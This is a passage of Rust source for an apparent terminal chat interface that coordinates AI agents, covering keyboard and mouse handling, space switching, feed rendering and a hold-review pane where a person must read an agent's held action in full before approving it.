                TermEvent::FocusGained => {
                    app.focused = true;
                    app.clear_unread_if_viewing_main();
                }
                TermEvent::Key(key) => {
                    app.focused = true;
                    app.clear_unread_if_viewing_main();
                    if handle_key(&k, &reader, person, me_key.as_deref(), &main_id, &mut app, &mut notifier, &notify_title, key)? {
                        break;
                    }
                }
                TermEvent::Mouse(m) => {
                    app.focused = true;
                    app.clear_unread_if_viewing_main();
                    handle_mouse(&k, &reader, person, me_key.as_deref(), &mut app, m);
                }
                // a paste is one edit at the cursor, line breaks kept, and never sends
                TermEvent::Paste(text) if app.panel.is_none() && !app.pulse.open => {
                    app.focused = true;
                    app.clear_unread_if_viewing_main();
                    app.paste(&text);
                }
                _ => {}
            }
        }
    }

    Ok(())
}

fn recipients(who: &Who, event: &kernel::Event) -> Vec<String> {
    let mut seen = HashSet::new();
    event.tags.iter().filter(|tag| kernel::lens::is_mention(tag) && seen.insert(*tag))
        .map(|tag| who.name(&tag[1..])).collect()
}

/// Per-mention wake status for an event, read from `Kernel::mention_reach` (the same check `emit`
/// uses). Deduped in tag order; mentions whose target has already woken past the event (`passed`)
/// are omitted.
fn event_mentions(k: &Kernel, who: &Who, event: &kernel::Event) -> Vec<MentionNote> {
    let mut seen = HashSet::new();
    let mut out = Vec::new();
    for to in event.tags.iter().filter(|t| kernel::lens::is_mention(t)).filter_map(|t| t.strip_prefix('@')) {
        if !seen.insert(to) {
            continue;
        }
        if let Ok(reach) = k.mention_reach(event, to) {
            if let Some(note) = MentionNote::from_reach(who, &reach) {
                out.push(note);
            }
        }
    }
    out
}

fn mentions_can_change(mentions: &[MentionNote]) -> bool {
    mentions.iter().any(|m| !matches!(m.wake, "person" | "unknown") && !matches!(m.detail, Some("self" | "undone")))
}

fn composer_flash(mentions: &[MentionNote]) -> Option<String> {
    if mentions.is_empty() {
        return None;
    }
    let parts: Vec<String> = mentions.iter().map(|m| format!("{}: {}", m.name, m.label())).collect();
    Some(format!("sent · {}", parts.join(" · ")))
}

fn refresh_main_mentions(k: &Kernel, who: &Who, feed: &mut [FeedItem]) {
    for item in feed {
        let Some(ev) = item.mention_event.as_ref() else { continue };
        let fresh = event_mentions(k, who, ev);
        if !mentions_can_change(&fresh) {
            item.mention_event = None;
        }
        item.mentions = fresh;
    }
}

fn load_space_feed(k: &Kernel, reader: &kernel::Session, who: &Who, space_name: &str) -> Vec<FeedItem> {
    let me_key = who.me.as_deref();
    let Ok(sid) = k.space_id(space_name) else {
        return vec![FeedItem {
            kind: FeedKind::System,
            author: NAME.to_string(),
            meta: String::new(),
            body: format!("Space #{space_name} not found."),
            quoted: None,
            orchestrator: false,
            at: None,
            recipients: Vec::new(),
            mentions: Vec::new(),
            mention_event: None,
        }];
    };
    let filter = Filter { spaces: vec![sid], ..Filter::default() };
    let Ok((events, _)) = reader.query(&filter, &kernel::Cursor::default(), 200) else {
        return Vec::new();
    };
    if events.is_empty() {
        return vec![FeedItem {
            kind: FeedKind::System,
            author: NAME.to_string(),
            meta: String::new(),
            body: format!("No events in #{space_name} yet."),
            quoted: None,
            orchestrator: false,
            at: None,
            recipients: Vec::new(),
            mentions: Vec::new(),
            mention_event: None,
        }];
    }
    let skip = events.len().saturating_sub(60);
    events
        .into_iter()
        .skip(skip)
        .map(|f| {
            let is_me = me_key == Some(f.event.by.as_str());
            let author = who.name(&f.event.by);
            let mut tags = Vec::new();
            match f.origin {
                Origin::Admitted => tags.push("admitted".to_string()),
                Origin::Outside => tags.push("outside".to_string()),
                Origin::Person => tags.push("person".to_string()),
                Origin::Internal => {}
            }
            if f.tainted {
                tags.push("tainted".to_string());
            }
            for t in f.event.tags.iter().filter(|t| !t.starts_with('@')).take(3) {
                tags.push(prompt::for_terminal(t));
            }
            tags.push(f.event.id[..8].to_string());
            let body = match &f.event.body {
                kernel::Body::Text(t) => prompt::for_terminal(t),
                kernel::Body::Blob(b) => blob_preview(&k.store, &b.blob),
            };
            let recipients = recipients(who, &f.event);
            let mentions = event_mentions(k, who, &f.event);
            FeedItem {
                kind: if is_me { FeedKind::Person } else { FeedKind::Agent },
                author,
                meta: tags.join(" · "),
                body,
                quoted: None,
                orchestrator: who.is_orchestrator(&f.event.by),
                at: Some(f.event.at.0),
                recipients,
                mentions,
                mention_event: None,
            }
        })
        .collect()
}

const BLOB_PREVIEW_MAX_BYTES: u64 = 256 * 1024;
const BLOB_PREVIEW_MAX_LINES: usize = 18;
const BLOB_PREVIEW_MAX_LINE_CHARS: usize = 240;

fn blob_preview(store: &kernel::store::Store, hash: &str) -> String {
    let short = &hash[..12.min(hash.len())];
    if let Some(size) = store.blob_size(hash) {
        if size > BLOB_PREVIEW_MAX_BYTES {
            return format!("(large blob, {size} bytes — `{NAME} fetch {hash}`)");
        }
    }
    let preview = store
        .get(hash)
        .ok()
        .flatten()
        .and_then(|bytes| String::from_utf8(bytes).ok())
        .map(|text| {
            let clean = prompt::for_terminal(&text);
            let mut truncated_line = false;
            let mut lines: Vec<String> = Vec::new();
            for line in clean.lines().take(BLOB_PREVIEW_MAX_LINES) {
                if line.chars().count() > BLOB_PREVIEW_MAX_LINE_CHARS {
                    truncated_line = true;
                    let cut: String = line.chars().take(BLOB_PREVIEW_MAX_LINE_CHARS).collect();
                    lines.push(format!("{cut}…"));
                } else {
                    lines.push(line.to_string());
                }
            }
            let more = clean.lines().count().saturating_sub(BLOB_PREVIEW_MAX_LINES);
            if more > 0 {
                format!("{}\n... (+{more} lines — `{NAME} fetch {hash}`)", lines.join("\n"))
            } else if truncated_line {
                format!("{}\n... (long lines truncated — `{NAME} fetch {hash}`)", lines.join("\n"))
            } else {
                lines.join("\n")
            }
        });
    preview.unwrap_or_else(|| format!("(binary blob {short} — `{NAME} fetch {hash}`)"))
}

fn switch_space(k: &Kernel, reader: &kernel::Session, me_key: Option<&str>, app: &mut App, target: &str) {
    let target = target.trim().trim_start_matches('#');
    if !app.snap.spaces.iter().any(|s| s.name == target) {
        app.flash(format!("No space named #{target}"));
        return;
    }
    app.active_space = target.to_string();
    app.scroll_up = 0;
    if app.active_space == prompt::FIRST_SPACE {
        app.unread_main = 0;
    } else if let Some(who) = Who::of(k, me_key) {
        app.space_feed = load_space_feed(k, reader, &who, &app.active_space);
    }
    app.flash(format!("Viewing #{}", app.active_space));
}

fn cycle_space(k: &Kernel, reader: &kernel::Session, me_key: Option<&str>, app: &mut App, delta: isize) {
    if app.snap.spaces.is_empty() {
        return;
    }
    let idx = app.snap.spaces.iter().position(|s| s.name == app.active_space).unwrap_or(0);
    let len = app.snap.spaces.len() as isize;
    let next = (idx as isize + delta).rem_euclid(len) as usize;
    let name = app.snap.spaces[next].name.clone();
    switch_space(k, reader, me_key, app, &name);
}

fn open_hold_pane(app: &mut App, hold_id: &str) {
    app.pane = Some(Pane { hold: hold_id.to_string(), top: 0, width: 0, rows: Vec::new(), drawn: Vec::new() });
    let short = &hold_id[..hold_id.len().min(8)];
    app.flash(format!("Hold {short}: PgUp/PgDn to read it all, Esc to close"));
}

fn answer_hold(k: &Kernel, person: Option<&str>, app: &mut App, arg: &str, say: Say) {
    let Some(who) = person else {
        app.flash("Read-only mode: no single person key on this node");
        return;
    };
    let on_screen = app.pane.as_ref().map(|p| p.hold.clone());
    let (hold, shown) = match choose(arg, say, &app.snap.holds, on_screen.as_deref(), &app.read) {
        Answer::Give { hold, shown } => (hold, shown),
        Answer::Refuse(why) => {
            app.flash(why);
            return;
        }
    };
    let kind = app.snap.holds.iter().find(|h| h.hold == hold).map(|h| h.kind.clone()).unwrap_or_default();
    match k.session_as(who).and_then(|me| me.answer(&hold, say, &shown)) {
        Ok(_) => {
            let verb = if say == Say::Yes { "Approved" } else { "Rejected" };
            app.push_main(FeedItem {
                kind: FeedKind::System,
                author: "you".to_string(),
                meta: String::new(),
                body: format!("{verb} hold {} ({kind})", &hold[..8]),
                quoted: None,
                orchestrator: false,
                at: Some(kernel::kernel::wall_clock()),
                recipients: Vec::new(),
                mentions: Vec::new(),
                mention_event: None,
            });
            app.flash(format!("{verb} {kind}"));
            app.pane = None;
        }
        Err(e) => app.flash(format!("Answer failed: {e}")),
    }
}

fn handle_mouse(k: &Kernel, reader: &kernel::Session, person: Option<&str>, me_key: Option<&str>, app: &mut App, m: MouseEvent) {
    // Pulse takes every mouse event while it is open: none reaches the chat under it
    if app.pulse.open {
        if app.pulse.mouse(m, &app.snap) == pulse::Action::Close {
            app.clear_unread_if_viewing_main();
        }
        return;
    }
    if let Some(panel) = &mut app.panel {
        if panel.mouse(&app.hits, m) {
            app.panel = None;
            app.clear_unread_if_viewing_main();
        }
        return;
    }
    let (x, y) = (m.column, m.row);
    match m.kind {
        MouseEventKind::ScrollUp => {
            if app.hits.agents_area.is_some_and(|r| contains(r, x, y)) {
                app.agents_scroll = app.agents_scroll.saturating_sub(3);
            } else {
                app.scroll(3);
            }
        }
        MouseEventKind::ScrollDown => {
            if app.hits.agents_area.is_some_and(|r| contains(r, x, y)) {
                app.agents_scroll = app.agents_scroll.saturating_add(3);
            } else {
                app.scroll(-3);
            }
        }
        MouseEventKind::Down(MouseButton::Left) => {
            if let Some((r, id)) = app.hits.hold_approve.clone() {
                if contains(r, x, y) {
                    answer_hold(k, person, app, &id[..id.len().min(8)], Say::Yes);
                    return;
                }
            }
            if let Some((r, id)) = app.hits.hold_reject.clone() {
                if contains(r, x, y) {
                    answer_hold(k, person, app, &id[..id.len().min(8)], Say::No);
                    return;
                }
            }
            if app.hits.hold_close.is_some_and(|r| contains(r, x, y)) {
                app.pane = None;
                return;
            }
            if app.hits.agents_tab.is_some_and(|r| contains(r, x, y)) {
                app.tab = CompactTab::Agents;
                return;
            }
            if app.hits.nav_tab.is_some_and(|r| contains(r, x, y)) {
                app.tab = CompactTab::Nav;
                return;
            }
            if app.hits.done_toggle.is_some_and(|r| contains(r, x, y)) {
                app.show_done = !app.show_done;
                if !app.show_done {
                    app.agents_scroll = 0;
                }
                return;
            }
            if let Some(hold_id) = app.hits.hold_rows.iter().find_map(|(r, id)| contains(*r, x, y).then(|| id.clone())) {
                open_hold_pane(app, &hold_id);
                return;
            }
            if let Some(name) = app.hits.top_spaces.iter().chain(&app.hits.space_rows).find_map(|(r, n)| contains(*r, x, y).then(|| n.clone())) {
                app.pane = None;
                switch_space(k, reader, me_key, app, &name);
            }
        }
        _ => {}
    }
}

/// A gated space or an outbox takes no line typed in the composer: a person's line there would
/// be judged by the gate or read as a pinned instruction by the agents behind the outbox.
fn read_only_badge<'a>(spaces: &'a [SpaceRow], active: &str) -> Option<&'a str> {
    spaces.iter().find(|s| s.name == active).map(|s| s.badge.as_str()).filter(|b| *b == "gated" || *b == "outbox")
}

fn contains(r: Rect, x: u16, y: u16) -> bool {
    x >= r.x && x < r.x.saturating_add(r.width) && y >= r.y && y < r.y.saturating_add(r.height)
}

#[allow(clippy::too_many_arguments)]
fn handle_key(k: &Kernel, reader: &kernel::Session, person: Option<&str>, me_key: Option<&str>, main_id: &str, app: &mut App, notifier: &mut Notifier, notify_title: &str, key: KeyEvent) -> Result<bool> {
    if key.modifiers.contains(KeyModifiers::CONTROL) && matches!(key.code, KeyCode::Char('c') | KeyCode::Char('q')) {
        return Ok(true);
    }
    let ctrl = key.modifiers.contains(KeyModifiers::CONTROL);
    // Ctrl+L enters Pulse from chat and leaves it from anywhere; while it is open it takes
    // every key, so none reaches the composer
    if app.pulse.open {
        match app.pulse.key(key, &app.snap) {
            pulse::Action::Quit => return Ok(true),
            pulse::Action::Close => app.clear_unread_if_viewing_main(),
            pulse::Action::Stay => {}
        }
        return Ok(false);
    }
    if ctrl && key.code == KeyCode::Char('l') {
        app.pulse.toggle();
        // Recheck grants before the very first frame, including on reopen.
        app.pulse.poll(reader, &app.snap, kernel::kernel::wall_clock());
        return Ok(false);
    }
    let requested = match (ctrl, key.code) {
        (true, KeyCode::Char('b')) => Some(details::View::Brief),
        (true, KeyCode::Char('w')) => Some(details::View::Worktrees),
        _ => None,
    };
    if let Some(view) = requested {
        if app.panel.as_ref().is_some_and(|panel| panel.view == view) {
            app.panel = None;
            app.clear_unread_if_viewing_main();
        } else if let Some(who) = Who::of(k, me_key) {
            let mut panel = details::Panel::new(view);
            panel.poll(reader, &who);
            app.panel = Some(panel);
        }
        return Ok(false);
    }
    if let Some(panel) = &mut app.panel {
        if key.code == KeyCode::Esc {
            app.panel = None;
            app.clear_unread_if_viewing_main();
        } else {
            panel.key(key.code);
        }
        return Ok(false);
    }
    if ctrl {
        match key.code {
            KeyCode::Char('o') => {
                app.hide_tools = !app.hide_tools;
                app.flash(if app.hide_tools { "Tool names hidden" } else { "Tool names shown" });
                return Ok(false);
            }
            KeyCode::Char('p') | KeyCode::Char('[') => {
                cycle_space(k, reader, me_key, app, -1);
                return Ok(false);
            }
            KeyCode::Char('n') | KeyCode::Char(']') => {
                cycle_space(k, reader, me_key, app, 1);
                return Ok(false);
            }
            KeyCode::Char('g') => {
                app.show_done = !app.show_done;
                if !app.show_done {
                    app.agents_scroll = 0;
                }
                app.flash(if app.show_done { "Showing unarmed agents" } else { "Collapsed unarmed agents" });
                return Ok(false);
            }
            KeyCode::Char('t') => {
                toggle_tree(app);
                return Ok(false);
            }
            KeyCode::Char('u') => {
                app.scroll(8);
                return Ok(false);
            }
            KeyCode::Char('d') => {
                app.scroll(-8);
                return Ok(false);
            }
            // a line break in the composer: what a terminal sends for Ctrl+J
            KeyCode::Char('j') => {
                app.insert_char('\n');
                return Ok(false);
            }
            _ => {}
        }
    }
    match key.code {
        KeyCode::Esc => {
            if app.pane.take().is_some() {
                return Ok(false);
            }
            if app.active_space != prompt::FIRST_SPACE {
                switch_space(k, reader, me_key, app, prompt::FIRST_SPACE);
                return Ok(false);
            }
            return Ok(true);
        }
        KeyCode::BackTab => {
            cycle_space(k, reader, me_key, app, 1);
        }
        KeyCode::Tab => {
            app.tab = match app.tab {
                CompactTab::Agents => CompactTab::Nav,
                CompactTab::Nav => CompactTab::Agents,
            };
        }
        KeyCode::PageUp => app.scroll(6),
        KeyCode::PageDown => app.scroll(-6),
        KeyCode::Left => {
            app.cursor_char = app.cursor_char.saturating_sub(1);
        }
        KeyCode::Right => {
            let len = app.input.chars().count();
            if app.cursor_char < len {
                app.cursor_char += 1;
            }
        }
        KeyCode::Home => app.line_home(),
        KeyCode::End => app.line_end(),
        // Up and Down move between the composer's rows; past its first or last row, the history
        KeyCode::Up if app.move_row(-1) => {}
        KeyCode::Down if app.move_row(1) => {}
        KeyCode::Up => {
            if !app.history.is_empty() {
                let idx = match app.history_idx {
                    None => app.history.len() - 1,
                    Some(0) => 0,
                    Some(i) => i - 1,
                };
                app.history_idx = Some(idx);
                app.input = app.history[idx].clone();
                app.cursor_char = app.input.chars().count();
            }
        }
        KeyCode::Down => {
            if let Some(i) = app.history_idx {
                if i + 1 < app.history.len() {
                    app.history_idx = Some(i + 1);
                    app.input = app.history[i + 1].clone();
                } else {
                    app.history_idx = None;
                    app.input.clear();
                }
                app.cursor_char = app.input.chars().count();
            }
        }
        KeyCode::Backspace => app.backspace(),
        KeyCode::Delete => app.delete(),
        // Alt+Enter is a line break in the composer; plain Enter sends
        KeyCode::Enter if key.modifiers.contains(KeyModifiers::ALT) => app.insert_char('\n'),
        KeyCode::Enter => {
            let line = app.input.trim().to_string();
            app.input.clear();
            app.cursor_char = 0;
            app.history_idx = None;
            app.scroll_up = 0;
            if line.is_empty() {
                return Ok(false);
            }
            app.history.push(line.clone());

            if settings::handle(k, person, app, &line) {
                return Ok(false);
            }
            if line == "/quit" || line == "/exit" {
                return Ok(true);
            }
            if line == "/clear" {
                app.main_feed.clear();
                app.flash("Cleared view");
                return Ok(false);
            }
            if line == "/tree" {
                toggle_tree(app);
                return Ok(false);
            }
            if line == "/unarmed" || line == "/done" {
                app.show_done = !app.show_done;
                if !app.show_done {
                    app.agents_scroll = 0;
                }
                app.flash(if app.show_done { "Showing unarmed agents" } else { "Collapsed unarmed agents" });
                return Ok(false);
            }
            if line == "/owed" || line == "/schedules" {
                if app.panel.as_ref().is_some_and(|panel| panel.view == details::View::Owed) {
                    app.panel = None;
                    app.clear_unread_if_viewing_main();
                } else {
                    app.panel = Some(details::Panel::new(details::View::Owed));
                }
                return Ok(false);
            }
            if line == "/notify" || line.starts_with("/notify ") {
                let arg = line.strip_prefix("/notify").unwrap_or("").trim().to_ascii_lowercase();
                match arg.as_str() {
                    "" => {
                        app.notify_mode = if app.notify_mode == NotifyMode::Off { NotifyMode::Unfocused } else { NotifyMode::Off };
                        app.flash(if app.notify_mode == NotifyMode::Off { "Notifications off" } else { "Notifications on (when unfocused)" });
                    }
                    "on" | "unfocused" => {
                        app.notify_mode = NotifyMode::Unfocused;
                        app.flash("Notifications on (when unfocused)");
                    }
                    "always" => {
                        app.notify_mode = NotifyMode::Always;
                        app.flash("Notifications on (even when focused)");
                    }
                    "off" | "mute" => {
                        app.notify_mode = NotifyMode::Off;
                        app.flash("Notifications off");
                    }
                    "test" => {
                        notifier.send(app.notify_mode, app.focused, NotifyKind::Test, notify_title, "Test notification from ekip");
                        app.flash("Sent test notification");
                    }
                    _ => app.flash("Usage: /notify [on|always|off|test]"),
                }
                return Ok(false);
            }
            // Quick space switching: `#work`, `#patches`, `#main`, or `/space work`
            if let Some(rest) = line.strip_prefix("/space ") {
                switch_space(k, reader, me_key, app, rest);
                return Ok(false);
            }
            if line.starts_with('#') && !line.contains(char::is_whitespace) && line.len() > 1 {
                switch_space(k, reader, me_key, app, &line[1..]);
                return Ok(false);
            }
            // T1: a hold is drawn whole with /hold <id>, and answered by its id
            let (command, arg) = line.split_once(' ').unwrap_or((line.as_str(), ""));
            if command == "/hold" || command == "/show" {
                let arg = arg.trim().to_ascii_lowercase();
                let found: Vec<&HoldRow> = app.snap.holds.iter().filter(|h| arg.len() >= 8 && h.hold.starts_with(&arg)).collect();
                match found.as_slice() {
                    [h] => {
                        let id = h.hold.clone();
                        open_hold_pane(app, &id);
                    }
                    [] => app.flash("Name a waiting hold by at least the first 8 hex digits of its id: /hold <id>"),
                    _ => app.flash("Several holds start with that: give more of the id"),
                }
                return Ok(false);
            }
            if command == "/approve" || command == "/reject" {
                let say = if command == "/approve" { Say::Yes } else { Say::No };
                answer_hold(k, person, app, arg, say);
                return Ok(false);
            }

            let Some(who) = person else {
                app.flash("Read-only: no single person key on this node");
                return Ok(false);
            };
            if let Some(badge) = read_only_badge(&app.snap.spaces, &app.active_space).map(str::to_string) {
                app.flash(format!("#{} is {badge}: read-only here. Use the CLI, or /hold and /approve", app.active_space));
                return Ok(false);
            }
            let target_space_id = if app.active_space == prompt::FIRST_SPACE {
                main_id.to_string()
            } else {
                match k.space_id(&app.active_space) {
                    Ok(id) => id,
                    Err(e) => {
                        app.flash(format!("Space error: {e}"));
                        return Ok(false);
                    }
                }
            };
            let tags: Vec<String> = if app.active_space == prompt::FIRST_SPACE {
                let agents = k.store.agent_keys().unwrap_or_default();
                let lower = line.to_ascii_lowercase();
                let direct_gardener = ["tidy", "gardener"].iter().any(|n| lower.starts_with(&format!("@{n}")) || lower.starts_with(&format!("{n},")) || lower.starts_with(&format!("{n}:")) || lower.starts_with(&format!("{n} ")));
                let target_names: &[&str] = if direct_gardener { &["gardener", "orchestrator", "first"] } else { &["orchestrator", "first"] };
                target_names
                    .iter()
                    .find_map(|n| agents.iter().find(|(name, _)| name == n))
                    .or(if agents.len() == 1 { agents.first() } else { None })
                    .map(|(_, key)| kernel::lens::mention(key))
                    .into_iter()
                    .collect()
            } else {
                Vec::new()
            };
            match k.session_as(who).and_then(|me| me.emit(&target_space_id, line.as_str(), &[], &tags, None, None)) {
                Ok(event) => {
                    let who_names = Who::of(k, me_key);
                    let recipients = who_names.as_ref().map(|w| recipients(w, &event)).unwrap_or_default();
                    let mentions = who_names.as_ref().map(|w| event_mentions(k, w, &event)).unwrap_or_default();
                    if let Some(msg) = composer_flash(&mentions) {
                        app.flash(msg);
                    }
                    if app.active_space == prompt::FIRST_SPACE {
                        let at = event.at.0;
                        let mention_event = mentions_can_change(&mentions).then_some(event);
                        app.push_main(FeedItem {
                            kind: FeedKind::Person,
                            author: "you".to_string(),
                            meta: String::new(),
                            body: line,
                            quoted: None,
                            orchestrator: false,
                            at: Some(at),
                            recipients,
                            mentions,
                            mention_event,
                        });
                    } else if let Some(w) = who_names {
                        app.space_feed = load_space_feed(k, reader, &w, &app.active_space);
                    }
                }
                Err(e) => app.flash(format!("Not sent: {e}")),
            }
        }
        KeyCode::Char(c) if !key.modifiers.contains(KeyModifiers::CONTROL) && !key.modifiers.contains(KeyModifiers::ALT) => {
            app.insert_char(c);
        }
        _ => {}
    }
    Ok(false)
}

/// T3: who wrote something, as the terminal UI names them. A label never stands alone: an
/// agent is its label and the start of its key, and a label that is a name the terminal gives
/// someone else (`you`, `node`, `person`, `adapter`, or `orchestrator` on any agent but the
/// orchestrator) is shown as the views show it, body and key first. `kind` and `full` are
/// `Names::kind` and `Names::key`.
fn name_of(kind: &str, full: &str, key: &str, me: bool, orchestrator: bool) -> String {
    if me {
        return "you".into();
    }
    let short = &key[..key.len().min(8)];
    match kind {
        "node" => "node".into(),
        "agent" if orchestrator => format!("orchestrator {short}"),
        "agent" => {
            let label = full.strip_suffix(')').and_then(|f| f.rsplit_once(" (")).map(|(_, l)| l);
            match label {
                Some(l) if !reserved(l, orchestrator) => format!("{l} {short}"),
                _ => prompt::for_terminal(full),
            }
        }
        _ => prompt::for_terminal(full),
    }
}

/// T3: what the feed says of a line's stamp: where it came from, when not from inside, and
/// whether it is tainted.
fn stamp_of(origin: Origin, tainted: bool) -> String {
    let mut out = Vec::new();
    match origin {
        Origin::Outside => out.push("outside"),
        Origin::Admitted => out.push("admitted"),
        Origin::Person | Origin::Internal => {}
    }
    if tainted && origin != Origin::Outside {
        out.push("tainted");
    }
    out.join(" · ")
}

/// T3: a name the terminal UI gives someone who is not this agent.
fn reserved(label: &str, orchestrator: bool) -> bool {
    matches!(label, "you" | "node" | "person" | "adapter" | "writer" | "ekip") || (label == "orchestrator" && !orchestrator)
}

/// T3: whom the terminal UI names: the names the views know, the person at this terminal, and
/// the orchestrator, by the key the person's own `up` kept under that name.
struct Who {
    names: kernel::views::Names,
    me: Option<String>,
    orchestrator: Option<String>,
}

impl Who {
    fn of(k: &Kernel, me: Option<&str>) -> Option<Who> {
        let names = kernel::views::Names::of(k, true).ok()?;
        Some(Who { names, me: me.map(String::from), orchestrator: orchestrator_key(k) })
    }

    fn name(&self, key: &str) -> String {
        name_of(self.names.kind(key), &self.names.key(key), key, self.me.as_deref() == Some(key), self.orchestrator.as_deref() == Some(key))
    }

    fn is_orchestrator(&self, key: &str) -> bool {
        self.orchestrator.as_deref() == Some(key)
    }
}

/// The orchestrator's key: the agent key kept here as `orchestrator` (or `first`), which only a
/// person's `up` or `spawn --name` makes; an agent's spawn names a key `agent-<id>`.
fn orchestrator_key(k: &Kernel) -> Option<String> {
    let agents = k.store.agent_keys().ok()?;
    ["orchestrator", "first"].iter().find_map(|n| agents.iter().find(|(name, _)| name == n)).map(|(_, key)| key.clone())
}

/// T1: all of a held action as the hold pane draws it: who, its body, and each item it refers to
/// (what it sends), each whole or said not to be. R1 and R4: each part is drawn by itself with
/// `prompt::for_hold`, which removes nothing and shows each control as a stand-in, and every line
/// of a body or a referred item sits behind a gutter, so nothing an agent wrote starts at the
/// margin where the pane's own headings are.
fn hold_text(c: &kernel::outbox::Card, by: &str) -> String {
    fn guttered(text: &str) -> String {
        prompt::for_hold(text).split('\n').map(|l| format!("{GUTTER}{l}")).collect::<Vec<_>>().join("\n")
    }
    let mut out = format!("hold {} · {} · by {}{}\n", &c.hold[..8], prompt::for_hold(&c.kind), prompt::for_hold(by), if c.tainted { " · tainted" } else { "" });
    out += &format!("── its body, {} bytes ──\n", c.size);
    match c.text.as_deref().filter(|_| c.whole) {
        Some(t) => out += &guttered(t),
        None => out += &format!("(not shown whole here: `{NAME} fetch {}`)", c.act),
    }
    for r in &c.refs {
        let mut stamp = Vec::new();
        if let Some(o) = r.origin {
            stamp.push(o.as_str().to_string());
        }
        if r.tainted {
            stamp.push("tainted".into());
        }
        if r.undone {
            stamp.push("undone".into());
        }
        out += &format!("\n── it sends {}, {} bytes{} ──\n", &r.id[..r.id.len().min(12)], r.size, if stamp.is_empty() { String::new() } else { format!(", {}", stamp.join(", ")) });
        match r.text.as_deref().filter(|_| r.whole) {
            Some(t) => out += &guttered(t),
            None => out += &format!("(not shown whole here: `{NAME} fetch {}`)", prompt::for_hold(&r.id)),
        }
    }
    out
}

/// R4: what stands in front of every line an agent wrote in the hold pane.
const GUTTER: &str = "│ ";

/// U1: draw every row of the hold approval pane as one plain span with the default style, never
/// inspecting payload text (preserving R1/R4 verbatim rendering and combining marks after `│ `).
fn style_hold_row(row: &str) -> Line<'static> {
    Line::from(Span::raw(row.to_string()))
}

/// Format the hold pane's one-line metadata header so `[tainted]` always appears beside the kind
/// badge and a long label truncates before pushing `[tainted]`, the key prefix, or status off-screen.
fn hold_header_line(hold: &HoldRow, read_done: bool, pct: usize, seen: usize, total: usize, width: usize) -> Line<'static> {
    let (by_name, by_key) = split_name_key(&hold.by);
    let kind_text = format!(" {} ", hold.kind);
    let taint_text = if hold.tainted { "  [tainted]" } else { "" };
    let key_suffix = by_key.map(|k8| format!(" {k8}")).unwrap_or_default();
    let base = kind_text.chars().count() + taint_text.chars().count() + "  by ".chars().count() + key_suffix.chars().count();
    let (status_text, status_style) = if !hold.all_whole {
        (format!("  · too large here (`{NAME} holds`)"), Style::default().fg(Color::Red))
    } else if read_done {
        ("  · ✓ read whole".to_string(), Style::default().fg(Color::Green).add_modifier(Modifier::BOLD))
    } else {
        let full = format!("  · {pct}% seen ({seen}/{total} rows — PgDn to read all)");
        if base + full.chars().count() + by_name.chars().count().min(8) <= width {
            (full, Style::default().fg(Color::Yellow))
        } else {
            (format!("  · {pct}% ({seen}/{total})"), Style::default().fg(Color::Yellow))
        }
    };
    let avail = width.saturating_sub(base + status_text.chars().count());
    let name_len = by_name.chars().count();
    let shown_name = if name_len <= avail {
        by_name.to_string()
    } else if avail > 1 {
        let kept: String = by_name.chars().take(avail - 1).collect();
        format!("{kept}…")
    } else if avail == 1 {
        "…".to_string()
    } else {
        String::new()
    };
    let mut meta = vec![Span::styled(kind_text, Style::default().fg(Color::Black).bg(Color::Yellow).add_modifier(Modifier::BOLD))];
    if hold.tainted {
        meta.push(Span::styled(taint_text, Style::default().fg(Color::Red).add_modifier(Modifier::BOLD)));
    }
    meta.push(Span::raw("  by "));
    if !shown_name.is_empty() {
        meta.push(Span::styled(shown_name.clone(), Style::default().add_modifier(Modifier::BOLD)));
    }
    if let Some(k8) = by_key {
        let k_text = if shown_name.is_empty() { k8.to_string() } else { format!(" {k8}") };
        meta.push(Span::styled(k_text, Style::default().fg(Color::DarkGray)));
    }
    meta.push(Span::styled(status_text, status_style));
    Line::from(meta)
}

/// T1: draw the hold in the pane, and remember which of its rows have been on screen.
fn draw_hold_pane(f: &mut Frame, area: Rect, app: &mut App) {
    let Some(pane) = app.pane.as_mut() else { return };
    let Some(hold) = app.snap.holds.iter().find(|h| h.hold == pane.hold).cloned() else { return };

    let outer = Block::default()
        .title(Span::styled(
            format!(" ▲ Hold Review · {} ", &hold.hold[..8]),
            Style::default().fg(Color::Yellow).add_modifier(Modifier::BOLD),
        ))
        .borders(Borders::ALL)
        .border_type(BorderType::Rounded)
        .border_style(Style::default().fg(Color::Yellow));
    let inner = outer.inner(area);
    f.render_widget(outer, area);

    let sections = Layout::default()
        .direction(Direction::Vertical)
        .constraints([Constraint::Length(2), Constraint::Min(3), Constraint::Length(2)])
        .split(inner);

    let (body_h, w) = (sections[1].height as usize, sections[1].width.max(1) as usize);
    if pane.width != w {
        pane.rows = rows_of(&hold.full, w);
        pane.drawn = vec![false; pane.rows.len()];
        pane.width = w;
    }
    pane.top = pane.top.min(pane.rows.len().saturating_sub(body_h));
    let whole = mark_drawn(&mut pane.drawn, pane.top, body_h);
    let id = &hold.hold[..8];
    if whole && hold.all_whole {
        app.read.insert(hold.hold.clone());
    }
    let read_done = app.read.contains(&hold.hold);
    let seen = pane.drawn.iter().filter(|d| **d).count();
    let total = pane.rows.len().max(1);
    let pct = (seen * 100) / total;

    // 1. Top metadata strip: `[tainted]` sits right beside the kind badge and `by_name` yields
    // width first so a long label can never push `[tainted]` or the key prefix off screen.
    let meta = hold_header_line(&hold, read_done, pct, seen, total, sections[0].width as usize);
    let rule = "─".repeat(sections[0].width as usize);
    f.render_widget(
        Paragraph::new(vec![meta, Line::from(Span::styled(rule.clone(), Style::default().fg(Color::DarkGray)))]),
        sections[0],
    );

    // 2. Verbatim scrollable body (every character preserved for T1/R1/R4)
    let lines: Vec<Line> = pane.rows.iter().skip(pane.top).take(body_h).map(|r| style_hold_row(r)).collect();
    f.render_widget(Paragraph::new(lines), sections[1]);

    // 3. Bottom interactive action bar (clicking enforces exact same `choose()` T1 rule)
    let btn_y = sections[2].y.saturating_add(1);
    let mut x = sections[2].x;
    let mut btns: Vec<Span> = Vec::new();
    if read_done && hold.all_whole {
        let lbl = format!(" ✓ Approve {id} ");
        let bw = lbl.chars().count() as u16;
        app.hits.hold_approve = Some((Rect { x, y: btn_y, width: bw, height: 1 }, hold.hold.clone()));
        btns.push(Span::styled(lbl, Style::default().fg(Color::Black).bg(Color::Green).add_modifier(Modifier::BOLD)));
        x = x.saturating_add(bw);
    } else {
        let lbl = if hold.all_whole { " ✓ Approve (scroll to end first) " } else { " ✓ Approve (too large here) " };
        let bw = lbl.chars().count() as u16;
        btns.push(Span::styled(lbl, Style::default().fg(Color::DarkGray).add_modifier(Modifier::DIM)));
        x = x.saturating_add(bw);
    }
